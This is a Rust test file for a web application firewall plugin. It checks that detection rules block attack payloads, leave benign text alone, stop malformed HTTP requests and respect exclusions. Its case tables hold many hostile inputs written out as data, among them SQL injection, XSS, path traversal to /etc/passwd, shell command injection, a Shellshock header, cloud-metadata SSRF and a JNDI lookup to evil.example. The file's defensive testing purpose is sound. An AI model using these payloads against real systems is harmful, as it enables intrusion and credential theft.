use super::*;
use crate::context::{PluginCtx, PluginState, RequestCoreView};
use crate::impls::test_support::mock_session;
use crate::runtime::PluginBuildContext;
use crate::traits::GatewayPlugin;

fn plugin_with(config: WafConfig) -> WafPlugin {
    WafPlugin::with_context(config, &PluginBuildContext::default()).expect("构造 Waf 插件应成功")
}

fn scan_rule_ids(
    plugin: &WafPlugin,
    target: WafTarget,
    field_name: Option<&str>,
    bytes: &[u8],
    decode: transform::DecodeMode,
) -> Vec<String> {
    plugin
        .compiled
        .scan_input(&rules::ScanInput {
            target,
            field_name,
            bytes,
            decode,
        })
        .into_iter()
        .map(|matched| matched.rule_id.into_owned())
        .collect()
}

async fn run_request(plugin: &WafPlugin, raw: &[u8]) -> PluginAction {
    let mut session = mock_session(raw).await;
    let mut state = PluginState::with_active_slot(0);
    let mut ctx = PluginCtx::new(RequestCoreView::default(), &mut state);
    plugin
        .request_filter(&mut session, &mut ctx)
        .resolve()
        .await
        .expect("请求头阶段不应异常")
}

type ScanCase<'a> = (
    WafTarget,
    Option<&'a str>,
    &'a [u8],
    transform::DecodeMode,
    &'a str,
);

#[test]
fn default_engine_matches_high_confidence_rule_subset() {
    let plugin = plugin_with(WafConfig::default());
    let cases: &[ScanCase<'_>] = &[
        (
            WafTarget::Query,
            Some("q"),
            b"admin' OR 1=1 --",
            transform::DecodeMode::FormEncoded,
            "942100",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"<script>alert(1)</script>",
            transform::DecodeMode::FormEncoded,
            "941100",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"information_schema.tables",
            transform::DecodeMode::FormEncoded,
            "942140",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"extractvalue(1,concat(0x7e,version()))",
            transform::DecodeMode::FormEncoded,
            "942151",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"select sleep(5)",
            transform::DecodeMode::FormEncoded,
            "942160",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"1 /*!50000union select 1*/",
            transform::DecodeMode::FormEncoded,
            "942500",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"document.cookie",
            transform::DecodeMode::FormEncoded,
            "941180",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"eval(atob('x'))",
            transform::DecodeMode::FormEncoded,
            "941390",
        ),
        (
            WafTarget::Path,
            None,
            b"/static/../../etc/passwd",
            transform::DecodeMode::PercentOnly,
            "930110",
        ),
        (
            WafTarget::Query,
            Some("file"),
            b"/etc/passwd",
            transform::DecodeMode::FormEncoded,
            "930120",
        ),
        (
            WafTarget::Path,
            None,
            b"/.git/config",
            transform::DecodeMode::PercentOnly,
            "930130",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"$(id)",
            transform::DecodeMode::FormEncoded,
            "932130",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b";cat /etc/passwd",
            transform::DecodeMode::FormEncoded,
            "932250",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"powershell -enc AAA",
            transform::DecodeMode::FormEncoded,
            "932120",
        ),
        (
            WafTarget::Header,
            Some("User-Agent"),
            b"() { :;}; /bin/bash",
            transform::DecodeMode::PercentOnly,
            "932160",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"line\r\nGET /admin HTTP/1.1",
            transform::DecodeMode::FormEncoded,
            "921110",
        ),
        (
            WafTarget::Body,
            Some("note"),
            b"x\r\nSet-Cookie: a=b",
            transform::DecodeMode::JsonEscaped,
            "921120",
        ),
        (
            WafTarget::Header,
            Some("X-Test"),
            b"value%0d%0aX-Injected: 1",
            transform::DecodeMode::PercentOnly,
            "921140",
        ),
        (
            WafTarget::Path,
            None,
            b"/api/%0d%0aX",
            transform::DecodeMode::PercentOnly,
            "921190",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"abc%00def",
            transform::DecodeMode::FormEncoded,
            "920270",
        ),
        (
            WafTarget::Header,
            Some("User-Agent"),
            b"sqlmap/1.8",
            transform::DecodeMode::PercentOnly,
            "913100",
        ),
        (
            WafTarget::Query,
            Some("code"),
            b"<?php system('id');",
            transform::DecodeMode::FormEncoded,
            "933100",
        ),
        (
            WafTarget::Query,
            Some("file"),
            b"php://filter/resource=index.php",
            transform::DecodeMode::FormEncoded,
            "933140",
        ),
        (
            WafTarget::Query,
            Some("code"),
            b"system('id')",
            transform::DecodeMode::FormEncoded,
            "933160",
        ),
        (
            WafTarget::Query,
            Some("file"),
            b"phar://evil.phar",
            transform::DecodeMode::FormEncoded,
            "933200",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"require('child_process')",
            transform::DecodeMode::FormEncoded,
            "934100",
        ),
        (
            WafTarget::Query,
            Some("url"),
            b"http://169.254.169.254/latest/meta-data",
            transform::DecodeMode::FormEncoded,
            "934110",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"__proto__",
            transform::DecodeMode::FormEncoded,
            "934130",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"{{config.__class__}}",
            transform::DecodeMode::FormEncoded,
            "934180",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"${jndi:ldap://evil.example/a}",
            transform::DecodeMode::FormEncoded,
            "944150",
        ),
        (
            WafTarget::Query,
            Some("q"),
            b"java.lang.Runtime",
            transform::DecodeMode::FormEncoded,
            "944100",
        ),
    ];
    for (target, field_name, bytes, decode, expected) in cases {
        let ids = scan_rule_ids(&plugin, *target, *field_name, bytes, *decode);
        assert!(
            ids.iter().any(|id| id == expected),
            "载荷 {:?} 应命中规则 [{}]，实际命中: {:?}",
            String::from_utf8_lossy(bytes),
            expected,
            ids
        );
    }
}

#[test]
fn new_rules_do_not_match_common_benign_text() {
    let plugin = plugin_with(WafConfig::default());
    let benign: &[&[u8]] = &[
        b"<?xml version=\"1.0\"?>",
        b"<root><item>ok</item></root>",
        b"app=shop&currency=USD&note=hello+world",
        b"sleep 5 minutes",
        b"email=alice@example.com",
        b"java.lang.String",
        b"path=/api/v1/items/list",
        b"evaluation=done",
        b"constructor=value",
        b"action=login",
        b"version=2026-12-22T10:00:00Z",
    ];
    for sample in benign {
        let ids = scan_rule_ids(
            &plugin,
            WafTarget::Query,
            Some("q"),
            sample,
            transform::DecodeMode::FormEncoded,
        );
        assert!(
            ids.is_empty(),
            "正常文本 {:?} 不应触发规则，实际命中: {:?}",
            String::from_utf8_lossy(sample),
            ids
        );
    }
}

#[test]
fn scanner_rule_only_inspects_user_agent_header() {
    let plugin = plugin_with(WafConfig::default());
    let user_agent = scan_rule_ids(
        &plugin,
        WafTarget::Header,
        Some("User-Agent"),
        b"sqlmap/1.8",
        transform::DecodeMode::PercentOnly,
    );
    assert!(user_agent.iter().any(|id| id == "913100"));
    let other_header = scan_rule_ids(
        &plugin,
        WafTarget::Header,
        Some("X-Test"),
        b"sqlmap/1.8",
        transform::DecodeMode::PercentOnly,
    );
    assert!(!other_header.iter().any(|id| id == "913100"));
}

#[tokio::test]
async fn structural_protocol_rules_report_rule_ids_and_block() {
    let plugin = plugin_with(WafConfig::default());
    let cases: &[(&[u8], &str)] = &[
        (
            b"GET /api HTTP/1.1\r\nHost: example.com\r\nContent-Length: 5\r\n\r\n",
            "920170",
        ),
        (
            b"GET /api HTTP/1.1\r\nHost: example.com\r\nTransfer-Encoding: chunked\r\n\r\n",
            "920171",
        ),
        (
            b"POST /api HTTP/1.1\r\nHost: example.com\r\nContent-Type: text/plain\r\nContent-Type: application/json\r\nContent-Length: 0\r\n\r\n",
            "920620",
        ),
    ];
    for (raw, expected) in cases {
        let session = mock_session(raw).await;
        let matches = inputs::scan_request_head(&plugin.compiled, &session);
        assert!(
            matches
                .iter()
                .any(|matched| matched.rule_id.as_ref() == *expected),
            "请求 {:?} 应命中结构规则 [{}]，实际: {:?}",
            String::from_utf8_lossy(raw),
            expected,
            matches
                .iter()
                .map(|matched| matched.rule_id.as_ref())
                .collect::<Vec<_>>()
        );
        assert!(
            matches!(
                run_request(&plugin, raw).await,
                PluginAction::ShortCircuit { status: 403, .. }
            ),
            "结构规则 [{}] 默认应拦截请求",
            expected
        );
    }
}

#[tokio::test]
async fn concrete_rule_exclusion_only_skips_targeted_rule() {
    let config = WafConfig {
        exclusions: vec![WafExclusion {
            rule_ids: vec!["942140".to_string()],
            target: WafTarget::Query,
            name: Some("search".to_string()),
        }],
        ..WafConfig::default()
    };
    let plugin = plugin_with(config);
    let excluded = b"GET /api?search=information_schema HTTP/1.1\r\nHost: example.com\r\n\r\n";
    assert_eq!(run_request(&plugin, excluded).await, PluginAction::Continue);
    let other = b"GET /api?other=information_schema HTTP/1.1\r\nHost: example.com\r\n\r\n";
    assert!(matches!(
        run_request(&plugin, other).await,
        PluginAction::ShortCircuit { status: 403, .. }
    ));

    let group_config = WafConfig {
        exclusions: vec![WafExclusion {
            rule_ids: vec!["SqlInjection".to_string()],
            target: WafTarget::Query,
            name: Some("search".to_string()),
        }],
        ..WafConfig::default()
    };
    let group_plugin = plugin_with(group_config);
    assert_eq!(
        run_request(&group_plugin, excluded).await,
        PluginAction::Continue
    );

    let structural_config = WafConfig {
        exclusions: vec![WafExclusion {
            rule_ids: vec!["920170".to_string()],
            target: WafTarget::Header,
            name: None,
        }],
        ..WafConfig::default()
    };
    let structural_plugin = plugin_with(structural_config);
    let get_with_body = b"GET /api HTTP/1.1\r\nHost: example.com\r\nContent-Length: 5\r\n\r\n";
    assert_eq!(
        run_request(&structural_plugin, get_with_body).await,
        PluginAction::Continue
    );
}

#[tokio::test]
async fn disabling_scanner_group_skips_only_that_group() {
    let mut config = WafConfig::default();
    config
        .rules
        .retain(|rule| *rule != WafRule::ScannerDetection);
    let plugin = plugin_with(config);
    let scanner = b"GET /api HTTP/1.1\r\nHost: example.com\r\nUser-Agent: sqlmap/1.8\r\n\r\n";
    assert_eq!(run_request(&plugin, scanner).await, PluginAction::Continue);

    let attack = b"GET /api?q=information_schema HTTP/1.1\r\nHost: example.com\r\n\r\n";
    assert!(matches!(
        run_request(&plugin, attack).await,
        PluginAction::ShortCircuit { status: 403, .. }
    ));
}

#[tokio::test]
async fn scanner_and_structural_rules_work_end_to_end() {
    let plugin = plugin_with(WafConfig::default());
    let scanner = b"GET /api HTTP/1.1\r\nHost: example.com\r\nUser-Agent: sqlmap/1.8\r\n\r\n";
    assert!(matches!(
        run_request(&plugin, scanner).await,
        PluginAction::ShortCircuit { status: 403, .. }
    ));
    let other_header = b"GET /api HTTP/1.1\r\nHost: example.com\r\nX-Test: sqlmap/1.8\r\n\r\n";
    assert_eq!(
        run_request(&plugin, other_header).await,
        PluginAction::Continue
    );
}
